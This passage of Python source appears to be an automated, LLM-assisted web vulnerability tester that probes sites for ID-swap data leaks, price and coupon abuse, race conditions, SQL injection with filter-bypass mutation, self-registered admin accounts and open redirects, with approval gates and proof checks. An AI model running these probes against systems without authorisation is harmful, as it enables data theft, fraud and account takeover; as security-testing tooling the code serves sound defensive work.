                        r"[A-Za-z0-9_-]{1,40}", param)):
                rejected += 1
                continue
            entry = next(e for e in self._surface
                         if e["path"] == endpoint)
            self._open(kind, endpoint, param, entry["method"],
                       note="LLM suggestion (untrusted until the "
                            "differential proves it): "
                            + str(sug.get("rationale") or "")[:120],
                       meta={"params": list(entry["params"]),
                             "fields": dict(entry["fields"]),
                             "llm_payload": payload})
            accepted += 1
        self._say("llm", f"{accepted} suggestion(s) accepted as "
                         f"hypotheses, {rejected} rejected by surface "
                         f"validation")

    # --------------------------------------------------------------- work

    def _work(self, h: Hypothesis) -> None:
        h.visits += 1
        pokes = self._craft_pokes(h)
        if not pokes:
            h.state = "parked"
            self._say("hypothesis", f"H{h.id} parked — no untried angle "
                                    f"right now, coming back to it")
            return
        # Honest dedupe: a thread whose every poke duplicates an
        # already-proven finding is a duplicate, not a new confirmation.
        untried = [p for p in pokes if p.technique not in h.tried]
        if untried and all(self._poke_already_proven(p) for p in untried):
            h.state = "duplicate"
            self._say("judgment", f"H{h.id} duplicates an already-proven "
                                  f"{_KIND_IMPACT.get(h.kind, h.kind)} "
                                  f"— counted once, not re-fired")
            return
        for poke in pokes:
            if not self._budget_left():
                return
            if poke.technique in h.tried:
                continue
            if poke.state_changing and not self._approve({
                    "kind": h.kind, "method": poke.method,
                    "url": poke.url, "state_changing": True,
                    "technique": poke.technique,
                    "hypothesis_id": h.id}):
                h.state = "blocked"
                self._say("judgment", f"H{h.id} blocked — state-changing "
                                      f"poke {poke.technique} not "
                                      f"approved; not fired, not "
                                      f"counted as tested")
                return
            h.tried.append(poke.technique)
            self._say("poke", f"H{h.id} → {poke.method} {poke.url}"
                              f"{(' body=' + poke.body) if poke.body else ''}"
                              f" [{poke.technique}]")
            outcome = self._execute(h, poke)
            if outcome in ("confirmed", "escalated", "refuted",
                           "duplicate", "blocked"):
                return
        if h.state == "open":
            h.state = "parked"
            self._say("hypothesis", f"H{h.id} parked — angles exhausted "
                                    f"for now ({', '.join(h.tried)})")

    def _poke_already_proven(self, poke: Poke) -> bool:
        path = urlsplit(poke.url).path
        return any(f.confidence == "confirmed"
                   and f.category == poke.impact
                   and poke.technique in f.tags
                   and urlsplit(f.endpoint).path == path
                   for f in self.findings)

    # ------------------------------------------------------- poke crafting

    def _craft_pokes(self, h: Hypothesis) -> list[Poke]:
        kind = h.kind
        if kind == "idor":
            return self._pokes_idor(h)
        if kind == "price-tamper":
            return self._pokes_price(h)
        if kind == "workflow-skip":
            return self._pokes_workflow(h)
        if kind == "coupon-abuse":
            return self._pokes_coupon(h)
        if kind == "injection":
            return self._pokes_injection(h)
        if kind == "sqli":
            return self._pokes_sqli(h)
        if kind == "waf-bypass":
            return self._pokes_waf_bypass(h)
        if kind == "mass-assignment":
            return self._pokes_mass_assignment(h)
        if kind == "race":
            return self._pokes_race(h)
        if kind == "redirect":
            return self._pokes_redirect(h)
        return []

    def _pokes_idor(self, h: Hypothesis) -> list[Poke]:
        pokes: list[Poke] = []
        m = re.search(r"^(.*?)/(\d+)/?$", h.endpoint)
        if m:  # path-carried id
            base, own = m.group(1), int(m.group(2))
            for other in (own + 1, own - 1):
                if other < 1 or other == own:
                    continue
                pokes.append(Poke(
                    technique=f"swap-id-{other}", method="GET",
                    url=self.client.base_url + f"{base}/{other}",
                    control_url=self.client.base_url + h.endpoint,
                    impact="data-read",
                    severity=_IMPACT_SEVERITY["data-read"],
                    meta={"own_id": str(own), "other_id": str(other),
                          "nonexistent_url": self.client.base_url
                          + f"{base}/{own + 99999}"}))
        else:  # query/form-carried id
            own = str(h.meta.get("own_value") or "1")
            others = [v for v in ("2", "1", "3") if v != own]
            for other in others[:2]:
                pokes.append(Poke(
                    technique=f"swap-id-{other}", method="GET",
                    url=_with_params(self.client.base_url + h.endpoint,
                                     {h.param or "id": other}),
                    control_url=_with_params(
                        self.client.base_url + h.endpoint,
                        {h.param or "id": own}),
                    impact="data-read",
                    severity=_IMPACT_SEVERITY["data-read"],
                    meta={"own_id": own, "other_id": other,
                          "nonexistent_url": _with_params(
                              self.client.base_url + h.endpoint,
                              {h.param or "id": "99999"})}))
        return pokes

    def _pokes_price(self, h: Hypothesis) -> list[Poke]:
        base = self.client.base_url + h.endpoint
        param = h.param or "price"
        # Success = a negative total/amount/balance the server computed,
        # absent from the positive-price control. Reflected price=-50
        # alone is furniture, not a finding.
        marker = re.compile(
            r"(?i)(?:total|amount(?:\s*due)?|balance|charge)\s*[:=]?\s*"
            r"-\d")
        if h.method == "POST":
            return [Poke(
                technique="negative-price", method="POST", url=base,
                body=_body_with(h, {param: "-50"}), marker=marker,
                control_url=base,
                control_body=_body_with(h, {param: "10"}),
                impact="price-manipulation", state_changing=True,
                severity=_IMPACT_SEVERITY["price-manipulation"])]
        return [Poke(
            technique="negative-price", method="GET",
            url=_with_params(base, {param: "-50"}), marker=marker,
            control_url=_with_params(base, {param: "10"}),
            impact="price-manipulation", state_changing=True,
            severity=_IMPACT_SEVERITY["price-manipulation"])]

    def _pokes_workflow(self, h: Hypothesis) -> list[Poke]:
        url = self.client.base_url + h.endpoint
        param = h.param or "step"
        marker = re.compile(
            r"(?i)\b(confirmed|complete[d]?|shipped|order placed|"
            r"successfully)\b")
        return [Poke(
            technique=f"skip-to-step-{step}", method="GET",
            url=_with_params(url, {param: step}), marker=marker,
            control_url=_with_params(url, {param: "1"}),
            impact="workflow-skip", state_changing=True,
            severity=_IMPACT_SEVERITY["workflow-skip"])
            for step in ("3", "99", "final")]

    def _coupon_codes(self) -> tuple[str, str, str]:
        """(reuse code, fresh race code, provenance).

        Discovered codes first — codes the app advertises. Otherwise
        generated probes: acceptance of a never-issued code, twice,
        is the abuse being proven, and refusal claims nothing.
        """
        codes = list(self._discovered_codes)
        if len(codes) >= 2:
            return codes[0], codes[1], "discovered from app responses"
        if len(codes) == 1:
            return codes[0], self._probe_code(), \
                "one discovered code + generated race probe"
        return self._probe_code(), self._probe_code(), \
            "generated probes (app advertised no code)"

    def _pokes_coupon(self, h: Hypothesis) -> list[Poke]:
        url = self.client.base_url + h.endpoint
        param = h.param or _coupon_param(h) or "code"
        reuse_code, race_code, provenance = self._coupon_codes()
        # Success = redemption language carrying a discount/amount, or
        # redemption language that an invalid-code control does not get.
        marker = re.compile(
            r"(?i)(redeemed|applied|discount|-\s?\d|%\s*off)")
        anti = re.compile(r"(?i)already used|already redeemed|"
                          r"single[- ]use|limit reached")
        reuse = Poke(technique="coupon-reuse", method="POST", url=url,
                     body=_body_with(h, {param: reuse_code}),
                     marker=marker, anti_marker=anti,
                     impact="coupon-reuse", state_changing=True,
                     severity=_IMPACT_SEVERITY["coupon-reuse"],
                     meta={"code": reuse_code, "provenance": provenance,
                           "param": param})
        race = Poke(technique="coupon-race", method="POST", url=url,
                    body=_body_with(h, {param: race_code}),
                    marker=marker, anti_marker=anti,
                    impact="race-condition", state_changing=True,
                    severity=_IMPACT_SEVERITY["race-condition"], race=True,
                    meta={"code": race_code, "provenance": provenance,
                          "param": param})
        return [reuse, race]

    def _pokes_injection(self, h: Hypothesis) -> list[Poke]:
        pokes = []
        llm_payload = h.meta.get("llm_payload")
        if llm_payload:
            pokes.append(self._sqli_poke(h, llm_payload, "llm-payload"))
        url = _with_params(self.client.base_url + h.endpoint,
                           {h.param or "q": "x'"})
        pokes.append(Poke(
            technique="error-probe", method="GET", url=url,
            marker=_SQL_ERROR_RE,
            control_url=_with_params(self.client.base_url + h.endpoint,
                                     {h.param or "q": "zdbenignterm"}),
            impact="sqli", severity=_IMPACT_SEVERITY["sqli"]))
        return pokes

    def _sqli_poke(self, h: Hypothesis, payload: str,
                   technique: str) -> Poke:
        return Poke(
            technique=technique, method="GET",
            url=_with_params(self.client.base_url + h.endpoint,
                             {h.param or "q": payload}),
            anti_marker=_WAF_RE,
            control_url=_with_params(self.client.base_url + h.endpoint,
                                     {h.param or "q": "zdbenignterm"}),
            impact="sqli", severity=_IMPACT_SEVERITY["sqli"],
            meta={"payload": payload})

    def _pokes_sqli(self, h: Hypothesis) -> list[Poke]:
        pokes = []
        if h.meta.get("llm_payload"):
            pokes.append(self._sqli_poke(h, h.meta["llm_payload"],
                                         "llm-payload"))
        pokes.append(self._sqli_poke(h, _SQLI_PAYLOAD, "union-extract"))
        return pokes

    def _pokes_waf_bypass(self, h: Hypothesis) -> list[Poke]:
        base_payload = h.meta.get("payload") or _SQLI_PAYLOAD
        ranked = self.lessons.rank("waf-bypass",
                                   h.meta.get("filter", "")[:40],
                                   list(Mutator.FAMILIES))
        return [self._sqli_poke(h, self.mutator.mutate(base_payload,
                                                       family),
                                f"mutate-{family}")
                for family in ranked]

    def _pokes_mass_assignment(self, h: Hypothesis) -> list[Poke]:
        privileged = self._privileged_paths()
        url = self.client.base_url + (privileged[0] if privileged else "")
        return [Poke(technique="register-role-admin", method="FLOW",
                     url=url, impact="admin-access", state_changing=True,
                     severity=_IMPACT_SEVERITY["admin-access"],
                     meta={"privileged_paths": privileged})]

    def _pokes_race(self, h: Hypothesis) -> list[Poke]:
        return self._pokes_coupon(h)[1:]

    def _pokes_redirect(self, h: Hypothesis) -> list[Poke]:
        return [Poke(
            technique="external-redirect", method="GET",
            url=_with_params(self.client.base_url + h.endpoint,
                             {h.param or "url": "https://example.com/"}),
            control_url=_with_params(self.client.base_url + h.endpoint,
                                     {h.param or "url": "/home"}),
            impact="open-redirect",
            severity=_IMPACT_SEVERITY["open-redirect"])]

    # ------------------------------------------------------------- execute

    def _execute(self, h: Hypothesis, poke: Poke) -> str:
        """Fire one poke and judge the answer.

        Returns confirmed|open|escalated|refuted|duplicate|blocked.
        """
        if poke.method == "FLOW":
            return self._execute_flow(h, poke)
        if poke.race:
            return self._execute_race(h, poke)
        if poke.technique == "coupon-reuse":
            return self._execute_coupon_reuse(h, poke)
        if poke.technique.startswith("swap-id-"):
            return self._execute_idor(h, poke)
        if poke.technique in ("union-extract", "llm-payload") or \
                poke.technique.startswith("mutate-"):
            return self._execute_sqli(h, poke)
        if poke.technique == "external-redirect":
            return self._execute_redirect(h, poke)
        obs = (self._post(poke.url, poke.body or "", poke.headers)
               if poke.method == "POST" else self._get(poke.url))
        if obs is None:
            return "open"
        if self._blocked(h, poke, obs):
            return "escalated" if h.state == "escalated" else "open"
        if not (poke.marker and poke.marker.search(obs.body)):
            return "open"
        # Differential control: the marker must not be page furniture.
        control = self._control(poke)
        if control is not None and poke.marker.search(control.body):
            self._say("judgment", f"H{h.id} marker also present on the "
                                  f"control — furniture, not proof")
            return "open"
        if poke.technique == "error-probe":
            # An SQL error is a lead, not a result — escalate to a
            # real extraction thread. The error-probe hypothesis is
            # NOT confirmed and no finding is claimed (honest counts).
            self._say("chain", f"H{h.id} error text shows input reaches "
                               f"a query — opening sqli extraction "
                               f"thread (lead only, nothing claimed)")
            nxt = self._open("sqli", h.endpoint, h.param, h.method,
                             note=f"chained from H{h.id}: SQL error on "
                                  f"single-quote probe, absent from "
                                  f"benign control",
                             meta=dict(h.meta), score_bump=10)
            nxt.score = max(nxt.score, h.score + 10)
            h.state = "escalated"
            return "escalated"
        return self._confirm(
            h, poke, obs, control=control,
            proof=f"{poke.technique} marker matched on payload "
                  f"response ({obs.status}) and is absent from the "
                  f"control response")

    def _control(self, poke: Poke) -> Observation | None:
        if not poke.control_url:
            return None
        if poke.method == "POST":
            return self._post(poke.control_url, poke.control_body or "")
        return self._get(poke.control_url)

    def _blocked(self, h: Hypothesis, poke: Poke,
                 obs: Observation) -> bool:
        """WAF/filter answer → open (or advance) a bypass thread."""
        # A bare 403 is usually auth, not a filter. Blocked means the
        # filter *said so* in the body.
        if not (obs.status >= 400 and _WAF_RE.search(obs.body)):
            return False
        if h.kind == "waf-bypass":
            self._say("judgment", f"H{h.id} {poke.technique} still "
                                  f"blocked ({obs.status}) — next "
                                  f"mutation family")
            return True
        self._say("judgment", f"H{h.id} blocked ({obs.status}) — the "
                              f"filter saw the payload; mutating it")
        bypass = self._open(
            "waf-bypass", h.endpoint, h.param, "GET",
            note=f"WAF blocked H{h.id}'s payload — evolve it",
            meta={**h.meta,
                  "payload": poke.meta.get("payload")
                  or _payload_of(poke.url, h.param) or _SQLI_PAYLOAD,
                  "filter": obs.body[:80]},
            score_bump=5)
        bypass.score = max(bypass.score, h.score + 5)
        h.state = "escalated"
        return True

    # ---------------------------------------------------------- IDOR judge

    def _execute_idor(self, h: Hypothesis, poke: Poke) -> str:
        """Identity-diff proof: the swapped id must return *another
        identity's* data — identity values absent from the own-id
        response and from a nonexistent-id control. A JSON brace, a
        200, or our own record echoed back proves nothing."""
        other = self._get(poke.url)
        if other is None or other.status >= 400:
            return "open"
        own = self._get(poke.control_url) if poke.control_url else None
        ghost = self._get(poke.meta["nonexistent_url"]) \
            if poke.meta.get("nonexistent_url") else None
        other_ids = _identity_values(other.body)
        own_ids = _identity_values(own.body) if own else set()
        ghost_ids = _identity_values(ghost.body) if ghost else set()
        foreign = {v for v in other_ids - own_ids - ghost_ids
                   if v != poke.meta.get("own_id")}
        # If the record names its id, it must be the *other* id.
        id_values = _identity_id_values(other.body)
        if id_values and poke.meta.get("other_id") not in id_values:
            foreign = set()
        if not foreign:
            self._say("judgment", f"H{h.id} swapped id answered "
                                  f"{other.status} but no foreign "
                                  f"identity data vs own/control — "
                                  f"not proof")
            return "open"
        proof = (f"swapped id {poke.meta.get('own_id')}→"
                 f"{poke.meta.get('other_id')} returned another "
                 f"identity's data {sorted(foreign)[:3]} — absent from "
                 f"own-id and nonexistent-id controls")
        return self._confirm(h, poke, other, proof=proof, control=ghost,
                             baseline=own)

    # ---------------------------------------------------------- SQLi judge

    def _execute_sqli(self, h: Hypothesis, poke: Poke) -> str:
        """Extracted-data differential: the payload response must carry
        data the benign control does not — the DB-computed canary, or
        a version token extracted by the UNION that appears in neither
        the control nor the payload itself. A bare version number in
        page furniture (present on control) proves nothing."""
        obs = self._get(poke.url)
        if obs is None:
            return "open"
        if self._blocked(h, poke, obs):
            return "escalated" if h.state == "escalated" else "open"
        control = self._control(poke)
        control_body = control.body if control else ""
        payload = poke.meta.get("payload", "")
        extracted = None
        if _SQLI_CANARY in obs.body and _SQLI_CANARY not in control_body \
                and _SQLI_CANARY not in payload:
            extracted = f"DB-computed canary {_SQLI_CANARY}"
        elif "version()" in payload.lower():
            fresh = [t for t in _VERSION_TOKEN_RE.findall(obs.body)
                     if t not in control_body and t not in payload]
            if fresh and obs.body != control_body:
                extracted = f"extracted DB version token {fresh[0]}"
        if not extracted:
            return "open"
        proof = (f"{extracted} in payload response, absent from benign "
                 f"control {poke.control_url}")
        return self._confirm(h, poke, obs, proof=proof, control=control)

    # ------------------------------------------------------- redirect judge

    def _execute_redirect(self, h: Hypothesis, poke: Poke) -> str:
        obs = self._get(poke.url)
        if obs is None:
            return "open"
        location = ""
        for k, v in obs.headers.items():
            if k.lower() == "location":
                location = v
        external = urlsplit(location).netloc == "example.com" or \
            re.search(r"(?i)(?:url=|href=[\"'])https://example\.com",
                      obs.body)
        if not external:
            return "open"
        control = self._control(poke)
        if control is not None:
            cloc = next((v for k, v in control.headers.items()
                         if k.lower() == "location"), "")
            if urlsplit(cloc).netloc == "example.com":
                return "open"  # furniture: always redirects there
        return self._confirm(
            h, poke, obs,
            proof=f"external redirect honored (Location: "
                  f"{location or 'body refresh'}) vs benign control",
            control=control)

    # --------------------------------------------------------- coupon judge

    def _execute_coupon_reuse(self, h: Hypothesis, poke: Poke) -> str:
        """Two-shot reuse: redeem once (baseline), then redeem AGAIN.

        The second redemption is the exploit; the first is the control.
        A second success with discount language means the single-use
        limit is not enforced server-side.
        """
        self._say("poke", f"H{h.id} → POST {poke.url} twice (baseline, "
                          f"then the same code again; "
                          f"{poke.meta.get('provenance', '')})")
        first = self._post(poke.url, poke.body or "")
        if first is None:
            return "open"
        second = self._post(poke.url, poke.body or "")
        if second is None:
            return "open"
        if poke.anti_marker and poke.anti_marker.search(second.body):
            self._say("judgment", f"H{h.id} sequential reuse refused "
                                  f"('already used') — is the "
                                  f"check-then-redeem window "
                                  f"racy?")
            return "open"
        if poke.marker and poke.marker.search(first.body) \
                and poke.marker.search(second.body):
            return self._confirm(h, poke, second, proof=(
                "the same code redeemed twice with discount applied "
                "both times — single-use limit not enforced "
                "server-side"), baseline=first)
        return "open"

    def _execute_race(self, h: Hypothesis, poke: Poke) -> str:
        """Fire the same limited-resource request concurrently.

        Approval was checked in _work before this poke. Clones keep
        the client's rate limit, noise governor, budget and scope —
        parallelism never strips the ceiling. If the governor
        serializes the burst and only one wins, that is the honest
        answer for this configuration.
        """
        remaining = self.max_requests - self._requests_made()
        n = min(6, remaining)
        if n < 2:
            self._say("judgment", f"H{h.id} race skipped — request "
                                  f"budget nearly spent")
            return "open"
        self._say("poke", f"H{h.id} → {n} concurrent {poke.method} "
                          f"{poke.url} (TOCTOU window, governor and "
                          f"rate limit intact)")
        wins = 0
        lock = threading.Lock()

        def one():
            nonlocal wins
            twin = self.client.clone()  # shared governor/budget/scope
            try:
                r = twin.request(poke.method, poke.url,
                                 data=poke.body or "")
            except Exception:
                r = None
            with lock:
                self._extra_requests += len(twin.transcript)
            if r is not None and poke.marker and \
                    poke.marker.search(r.text or "") and not (
                        poke.anti_marker
                        and poke.anti_marker.search(r.text or "")):
                with lock:
                    wins += 1

        with ThreadPoolExecutor(max_workers=n) as pool:
            list(pool.map(lambda _: one(), range(n)))
        if wins > 1:
            obs = Observation(url=poke.url, status=200, length=0,
                              elapsed_ms=0, method=poke.method,
                              body=f"{wins}/{n} concurrent requests won")
            return self._confirm(h, poke, obs, proof=(
                f"{wins}/{n} concurrent redeems succeeded — the "
                f"check-then-redeem window is racy"))
        self._say("judgment", f"H{h.id} race refuted — {wins}/{n} won, "
                              f"the window is not exploitable here")
        return "open"

    # ------------------------------------------------------------ flow judge

    def _execute_flow(self, h: Hypothesis, poke: Poke) -> str:
        """Mass-assignment chain, built from discovered surface only:
        register endpoint + its fields, login endpoint, and privileged
        paths the app advertises. Proof is differential: the
        privileged path refuses us before, and serves privileged
        content to the self-registered role-carrying account after.
        """
        privileged = poke.meta.get("privileged_paths") or []
        register = self._find_entries(_REGISTER_RE, "POST") \
            or self._find_entries(_REGISTER_RE)
        login = self._find_entries(_LOGIN_RE, "POST") \
            or self._find_entries(_LOGIN_RE)
        if not privileged or not register:
            self._say("judgment", f"H{h.id} no discovered register "
                                  f"endpoint / privileged path pair — "
                                  f"cannot prove mass-assignment, "
                                  f"parking instead of guessing paths")
            h.state = "parked"
            return "open"
        base = self.client.base_url
        # Control first: privileged path without any account.
        control = self._get(base + privileged[0])
        user = f"zdbrain{uuid.uuid4().hex[:8]}"
        reg_entry = register[0]
        reg_body = _flow_body(reg_entry, user, role=True)
        reg = self._post(base + reg_entry["path"], reg_body)
        if reg is None or reg.status >= 400:
            self._say("judgment", f"H{h.id} register refused "
                                  f"({reg.status if reg else 'no answer'})"
                                  f" — flow dead")
            return "open"
        headers: dict[str, str] = {}
        token = _extract_token(reg.body)
        if login:
            login_body = _flow_body(login[0], user, role=False)
            login_obs = self._post(base + login[0]["path"], login_body)
            if login_obs is not None:
                token = _extract_token(login_obs.body) or token
        if token:
            headers = {"Authorization": token}
        for path in privileged:
            for hdrs in (headers,
                         {"Authorization": f"Bearer {token}"}
                         if token else {}):
                admin = self._get(base + path, headers=hdrs or None)
                if admin is None or admin.status != 200:
                    continue
                control_body = control.body if control else ""
                privileged_content = _PRIVILEGED_RE.search(admin.body) \
                    or len(admin.body) > len(control_body) + 20
                if privileged_content and admin.body != control_body:
                    self._say("chain",
                              f"H{h.id} tiny+tiny=critical: register "
                              f"trusts client role fields + account "
                              f"authorizes {path} — self-made "
                              f"privileged account")
                    poke.url = base + path
                    return self._confirm(h, poke, admin, proof=(
                        f"registered with client-supplied role fields, "
                        f"authenticated, {path} answered 200 with "
                        f"privileged content ({admin.body[:120]!r}); "
                        f"unauthenticated control answered "
                        f"{control.status if control else 'n/a'}"),
                        control=control)
        self._say("judgment", f"H{h.id} role field ignored or privileged "
                              f"paths still refuse — refuted")
        h.state = "refuted"
        return "refuted"

    # ------------------------------------------------------------- confirm

    def _confirm(self, h: Hypothesis, poke: Poke, obs: Observation,
                 proof: str | None = None,
                 control: Observation | None = None,
                 baseline: Observation | None = None) -> str:
        """Route a candidate through the central validation gate.

        The brain claims nothing itself: the finding starts suspected,
        its evidence quote is verified verbatim, and
        ``validation.calibrate`` decides confirmed vs lead. Only a
        gate-confirmed finding confirms the hypothesis, counts in the
        headline, and chains.
        """
        impact = poke.impact or h.kind
        detail = proof or (f"differential holds on {obs.url} "
                           f"({obs.status}, {obs.length}b)")
        # One bug, one finding: same impact+technique+endpoint already
        # proven is a duplicate thread, not a second confirmation.
        if self._poke_already_proven(poke):
            h.state = "duplicate"
            self._say("judgment", f"H{h.id} duplicates an already-proven "
                                  f"{impact} — counted once")
            return "duplicate"
        title = _IMPACT_TITLE.get(impact, impact)
        finding = Finding(
            title=f"[brain] {title}: {h.title}",
            severity=poke.severity, category=impact,
            endpoint=poke.url,
            description=(f"Hypothesis H{h.id} ({h.note or h.title}) was "
                         f"tested by {poke.technique}. {detail}"),
            remediation="Validate authorization, state and price "
                        "server-side; never trust client-supplied fields.",
            confidence="suspected",  # earned at the gate, never assumed
            evidence=Evidence(
                method=poke.method if poke.method != "FLOW" else "GET",
                url=poke.url, request_body=poke.body,
                status=obs.status or None,
                response_headers=obs.headers,
                response_body=obs.body[:2000]),
            tags=["brain", f"hypothesis:{h.id}", poke.technique])
        if baseline is not None:
            finding.baseline_evidence = Evidence(
                method=baseline.method, url=baseline.url,
                status=baseline.status,
                response_headers=baseline.headers,
                response_body=baseline.body[:2000], role="baseline")
        if control is not None:
            finding.negative_control_evidence = Evidence(
                method=control.method, url=control.url,
                status=control.status,
                response_headers=control.headers,
                response_body=control.body[:2000],
                role="negative_control")
        enforce_quote(finding)
        # The gate decides on a confirmed *claim*; we present the claim
        # with its proof and accept the gate's verdict either way.
        finding.confidence = "confirmed"
        _gate_calibrate(finding)
        self.findings.append(finding)
        if finding.classification != "confirmed" or \
                finding.confidence != "confirmed":
            h.state = "parked"
            self._say("judgment", f"H{h.id} candidate downgraded by the "
                                  f"validation gate to "
                                  f"{finding.classification} — lead "
                                  f"recorded, not counted as confirmed")
            return "open"
        h.state = "confirmed"
        self._capabilities.add(impact)
        self._say("judgment", f"H{h.id} CONFIRMED ({impact}) — {detail}")
        self._say("proof", f"IMPACT: {impact} via {poke.technique} — "
                           f"{detail}")
        self._chain(h, poke, obs)
        return "confirmed"

    # ------------------------------------------------------------- chains

    def _chain(self, h: Hypothesis, poke: Poke, obs: Observation) -> None:
        """Goal-directed capability chaining (generalized, not one chain).

        Rules read (proven capability × discovered surface × goals)
        and open the next thread a human would pull. Each rule fires
        through the notebook dedupe, so it cannot clone threads.
        """
        body = obs.body or ""
        if _LEAK_RE.search(body):
            self._capabilities.add("role-leak")
        # Winning mutation → remember it (persisted via knowledge).
        if h.kind == "waf-bypass" and poke.technique.startswith("mutate-"):
            family = poke.technique[len("mutate-"):]
            self.lessons.record("waf-bypass",
                                h.meta.get("filter", "")[:40], family)
            self._say("learning",
                      f"remembered: mutation family '{family}' beats "
                      f"this filter — starting warm next time")
        rules = []
        # Role leak / foreign data + a register surface → admin goal.
        if self._capabilities & {"role-leak", "data-read"} and \
                self._find_entries(_REGISTER_RE):
            rules.append(("mass-assignment", h.endpoint, "role", "POST",
                          "capability leak/data-read + register surface "
                          "→ try minting a privileged account "
                          "(tiny + tiny = critical)"))
        # SQLi proven → data goal: look for object references to read.
        if "sqli" in self._capabilities:
            for e in self._surface:
                if re.search(r"/\d+/?$", e["path"]):
                    rules.append(("idor", e["path"], "id", "GET",
                                  "sqli capability + object-reference "
                                  "surface → read foreign records"))
                    break
        # Money/logic win → the rest of the money surface.
        if self._capabilities & {"price-manipulation", "coupon-reuse",
                                 "race-condition", "workflow-skip"}:
            for e in self._surface:
                if re.search(r"(checkout|payment|order|redeem|coupon)",
                             e["path"], re.I):
                    kind = "coupon-abuse" if re.search(
                        r"(redeem|coupon)", e["path"], re.I) \
                        else "price-tamper"
                    param = "" if kind == "coupon-abuse" else \
                        next((p for p in e["params"]
                              if re.search(r"price|amount|total", p, re.I)),
                             "")
                    if param or kind == "coupon-abuse":
                        rules.append((kind, e["path"], param, e["method"],
                                      "money/logic capability proven → "
                                      "press the rest of the money "
                                      "surface"))
        # Admin proven → press privileged object references.
        if "admin-access" in self._capabilities:
            for e in self._surface:
                if _PRIVILEGED_RE.search(e["path"]) and (
                        e["params"] or re.search(r"/\d+/?$", e["path"])):
                    rules.append(("idor", e["path"],
                                  e["params"][0] if e["params"] else "id",
                                  "GET",
                                  "admin capability → enumerate "
                                  "privileged object references"))
        for kind, endpoint, param, method, why in rules:
            if self.notebook.find(kind, endpoint, param) is not None:
                continue
            nxt = self._open(kind, endpoint, param, method,
                             note=f"chained from H{h.id}: {why}",
                             meta={"params": [], "fields": {}},
                             score_bump=10)
            nxt.score = max(nxt.score, 95)
            self._say("chain", f"H{h.id} ({poke.impact}) → H{nxt.id} "
                               f"{kind} on {endpoint}: {why} "
                               f"[goals: {', '.join(self.goals)}]")

    # --------------------------------------------------------------- grit

    def _grit_reopen(self) -> bool:
        """Stuck is an angle problem, not a verdict. Reopen a thread.

        A thread with genuinely no untried poke is closed honestly
        ("refuted — every angle tried"), never left to spin.
        Escalated/duplicate/blocked threads are terminal and honest.
        """
        for h in sorted(self.notebook.parked(), key=lambda x: x.visits):
            untried = [p for p in self._craft_pokes(h)
                       if p.technique not in h.tried]
            if not untried:
                h.state = "refuted"
                self._say("judgment", f"H{h.id} closed — every angle "
                                      f"tried ({', '.join(h.tried)})")
                continue
            h.state = "open"
            self._stall = 0
            self._say("grit", f"stuck — reopening H{h.id} ({h.kind}) with "
                              f"a fresh angle instead of calling it "
                              f"hardened")
            return True
        return False

    # ------------------------------------------------------------- verdict

    def _verdict(self) -> str:
        counts = self.notebook.counts()
        confirmed_findings = sum(1 for f in self.findings
                                 if f.confidence == "confirmed")
        leads = sum(1 for f in self.findings
                    if f.confidence != "confirmed")
        open_ = counts.get("open", 0) + counts.get("parked", 0)
        verdict = (f"UNKNOWN until proven otherwise: "
                   f"{confirmed_findings} confirmed finding(s), "
                   f"{leads} lead(s); hypotheses "
                   f"{counts.get('confirmed', 0)} confirmed, "
                   f"{counts.get('refuted', 0)} refuted, "
                   f"{counts.get('escalated', 0)} escalated, "
                   f"{counts.get('duplicate', 0)} duplicate, "
                   f"{counts.get('blocked', 0)} blocked-by-approval, "
                   f"{open_} open threads revisit later — 'looks "
                   f"hardened' is a state of budget, not a state of "
                   f"target")
        self._say("verdict", verdict)
        return verdict


# ---------------------------------------------------------------------------
# surface normalization + discovery
# ---------------------------------------------------------------------------

def _entry(path: str, method: str = "GET", params=None,
           fields: dict | None = None) -> dict:
    fields = dict(fields or {})
    names = list(params or [])
    for name in fields:
        if name not in names:
            names.append(name)
    return {"path": path, "method": (method or "GET").upper(),
            "params": names, "fields": fields}


def _normalize_surface(surface) -> list[dict]:
    """Accept the shapes discovery actually produces.

    List entries: {"path"|"url", "method", "params": list|dict,
    "fields": dict, "form": {...}, "forms": [...]} or bare path
    strings. Or a dict: {"endpoints": [...], "forms": [...]}.
    Form fields (list of {name, value, type} or dict) become params
    with their default values preserved as surface evidence.
    """
    if isinstance(surface, dict):
        raw = list(surface.get("endpoints") or []) \
            + list(surface.get("surface") or [])
        forms = list(surface.get("forms") or [])
        raw += [{"form": f} for f in forms]
    else:
        raw = list(surface or [])
    entries: list[dict] = []
    for item in raw:
        if isinstance(item, str):
            entries.append(_entry_from_url(item, "GET"))
            continue
        if not isinstance(item, dict):
            continue
        forms = []
        if isinstance(item.get("form"), dict):
            forms.append(item["form"])
        forms += [f for f in (item.get("forms") or [])
                  if isinstance(f, dict)]
        for form in forms:
            entries.append(_entry_from_form(form))
        path = item.get("path") or item.get("url") or item.get("endpoint")
        if not path and not forms:
            continue
        if path:
            params = item.get("params") or item.get("parameters") or []
            fields = dict(item.get("fields") or {})
            if isinstance(params, dict):
                fields = {**{k: str(v) for k, v in params.items()},
                          **fields}
                params = list(params)
            entry = _entry_from_url(str(path),
                                    str(item.get("method") or "GET"))
            for name in params:
                if isinstance(name, dict):  # {name, value} param spec
                    fields.setdefault(str(name.get("name")),
                                      str(name.get("value") or ""))
                    name = name.get("name")
                if name and str(name) not in entry["params"]:
                    entry["params"].append(str(name))
            entry["fields"] = {**entry["fields"], **fields}
            entries.append(entry)
    # Dedupe identical method+path+params, merging fields.
    merged: dict[str, dict] = {}
    for e in entries:
        key = f"{e['method']} {e['path']} {','.join(sorted(e['params']))}"
        if key in merged:
            merged[key]["fields"] = {**e["fields"],
                                     **merged[key]["fields"]}
        else:
            merged[key] = e
    return list(merged.values())


def _entry_from_url(url: str, method: str) -> dict:
    parts = urlsplit(url)
    path = parts.path or "/"
    fields = dict(parse_qsl(parts.query, keep_blank_values=True))
    return _entry(path, method, list(fields), fields)


def _entry_from_form(form: dict) -> dict:
    action = str(form.get("action") or form.get("url")
                 or form.get("path") or "/")
    method = str(form.get("method") or "GET").upper()
    fields: dict[str, str] = {}
    raw_fields = form.get("fields") or form.get("inputs") or []
    if isinstance(raw_fields, dict):
        fields = {str(k): str(v) for k, v in raw_fields.items()}
    else:
        for f in raw_fields:
            if isinstance(f, dict) and f.get("name"):
                fields[str(f["name"])] = str(f.get("value") or "")
            elif isinstance(f, str):
                fields[f] = ""
    entry = _entry_from_url(action, method)
    entry["fields"] = {**entry["fields"], **fields}
    for name in fields:
        if name not in entry["params"]:
            entry["params"].append(name)
    return entry


class _FormParser(HTMLParser):
    """Forms + links + script sources from an HTML body."""

